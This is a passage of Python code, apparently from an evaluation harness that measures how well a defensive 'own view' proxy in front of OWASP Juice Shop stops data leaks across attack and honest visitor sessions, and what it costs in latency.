    out: dict = {"attack": {}, "benign": {}}
    for stream, kind in dict.fromkeys((r["stream"], r["kind"]) for r in rows):
        mine = [r for r in rows if (r["stream"], r["kind"]) == (stream, kind)]
        asked = [q for r in mine for q in r["requests"]]
        out[stream][kind] = {
            "sessions": len(mine), "also_caught": sum(r["diverted"] for r in mine), "foreign_values": sum(len({f for q in r["requests"] for f in q["foreign"]}) for r in mine),
            "foreign_values_undefended": sum(len({f for q in r["requests"] for f in q["foreign_plain"]}) for r in mine),
            "answers_unchanged": f"{sum(q['same'] for q in asked)}/{len(asked)}"}
        if any("guesses" in r for r in mine):
            out[stream][kind]["guesses_confirmed"] = sum(r["guesses"] for r in mine)
        for what in {w for r in mine for w in r["kept"]}:
            out[stream][kind][what] = f"{sum(r['kept'].get(what, False) for r in mine)}/{len(mine)}"
        if any("read" in r for r in mine):
            out[stream][kind]["blind_reading_ended_with"] = dict(Counter(r["read"] for r in mine))
            out[stream][kind]["and_undefended_with"] = dict(Counter(r["read_undefended"] for r in mine))
    honest = [q for r in rows if r["stream"] == "benign" for q in r["requests"]]
    ms = sorted(q["ms"] for q in honest) or [0]
    out["attack_ms_median"] = round(statistics.median([q["ms"] for r in rows if r["stream"] == "attack" for q in r["requests"]] or [0]), 1)
    out["honest_unchanged"] = f"{sum(q['same'] for q in honest)}/{len(honest)}"
    for name, holds in (("first_set", lambda k: k not in EVERYDAY and k not in UNSEEN), ("second_set", EVERYDAY.__contains__),
                        ("both_as_fixed_in_advance", lambda k: k not in UNSEEN), ("third_set", UNSEEN.__contains__)):
        some = [q for r in rows if r["stream"] == "benign" and holds(r["kind"]) for q in r["requests"]]
        if some:
            out[f"honest_unchanged_{name}"] = f"{sum(q['same'] for q in some)}/{len(some)}"
    out["honest_ms"] = {"median": round(statistics.median(ms), 1), "p95": round(ms[int(.95 * len(ms))], 1)}
    differ: dict[str, list] = {}
    for q in honest:
        if not q["same"]:
            differ.setdefault(f"{q['method']} {q['path']} {q['status'][0]}/{q['status'][1]}", [0, q["where"]])[0] += 1
    out["honest_differences"] = differ
    return out


def main() -> None:
    ap = argparse.ArgumentParser(description="Own view on Juice Shop: leaks and honest cost.")
    ap.add_argument("--sessions", type=int, default=4, help="per kind of visitor")
    ap.add_argument("--seed", type=int, default=DEV_SEED)
    ap.add_argument("--fresh-seeds", action="store_true", help="kept aside for a reported run; use them once")
    ap.add_argument("--port", type=int, default=24000, help="and the nine after it, for every shard")
    ap.add_argument("--shards", type=int, default=1, help="this many separate sets of copies at once; 1 for the times")
    ap.add_argument("--only", choices=("benign", "attack"), default=None, help="one side only, while working on it")
    ap.add_argument("--third-set", action="store_true", help="of the honest visitors, those of the third set alone")
    ap.add_argument("--nobody-moved", action="store_true", help="the meter's verdict is logged and moves nobody")
    ap.add_argument("--restart-every", type=int, default=0, metavar="N", help="stop the proxy and start it again before every N-th request")
    ap.add_argument("--redact", action="store_true",
                    help="for comparison: the real answer with other people's values blacked out (tools/redacting_proxy.py). Nobody is moved")
    ap.add_argument("--without", action="store_true", help="the same proxy with own view off, for the times")
    ap.add_argument("--learnt", default="", metavar="DIR", help="what adf.protect has found, instead of the settings written by hand")
    ap.add_argument("--out", default="data/eval/own_view_dev.json")
    args = ap.parse_args()
    learnt_settings.use(args.learnt)
    if args.fresh_seeds:
        args.seed = FRESH_SEED
        if os.path.exists(args.out):
            raise SystemExit(f"{args.out} exists: the reported run is made once.")
    started = time.time()
    if args.sessions % args.shards:
        raise SystemExit("--sessions must be a multiple of --shards")
    each = args.sessions // args.shards
    with ProcessPoolExecutor(args.shards) as pool:      # processes: the pause between two logins is per process
        jobs = [pool.submit(run, k * each, each, args.seed, args.port + 10 * k, not args.without, args.only,
                            not (args.nobody_moved or args.redact), args.third_set, args.restart_every,
                            "tools.redacting_proxy:app" if args.redact else "adf.proxy:app") for k in range(args.shards)]
        parts = [j.result() for j in jobs]
    done = {"rows": [r for p in parts for r in p["rows"]], "notes": dict(sum((Counter(p["notes"]) for p in parts), Counter())),
            "stored_differently": [p["stored_differently"] for p in parts if p["stored_differently"]]}
    result = {"seed": args.seed, "sessions_per_kind": args.sessions, "own_view": not args.without, "redaction_instead": args.redact, "suspects_moved": not (args.nobody_moved or args.redact),
              "proxy_restarted_every": args.restart_every,
              "summary": summarise(done["rows"]),
              "stored_differently_after_honest_visitors": done["stored_differently"], "notes": done["notes"], "rows": done["rows"]}
    for q in (q for r in result["rows"] for q in r["requests"]):
        q["foreign_plain"], q["ms"] = len(q["foreign_plain"]), round(q["ms"], 1)       # a count is enough, and short
    Path(args.out).write_text(json.dumps(result, separators=(",", ":")) + "\n", encoding="utf-8")
    print(json.dumps({k: v for k, v in result.items() if k != "rows"}, indent=1, ensure_ascii=False))
    print(f"wrote {args.out} ({time.time() - started:.0f}s)")


if __name__ == "__main__":
    main()
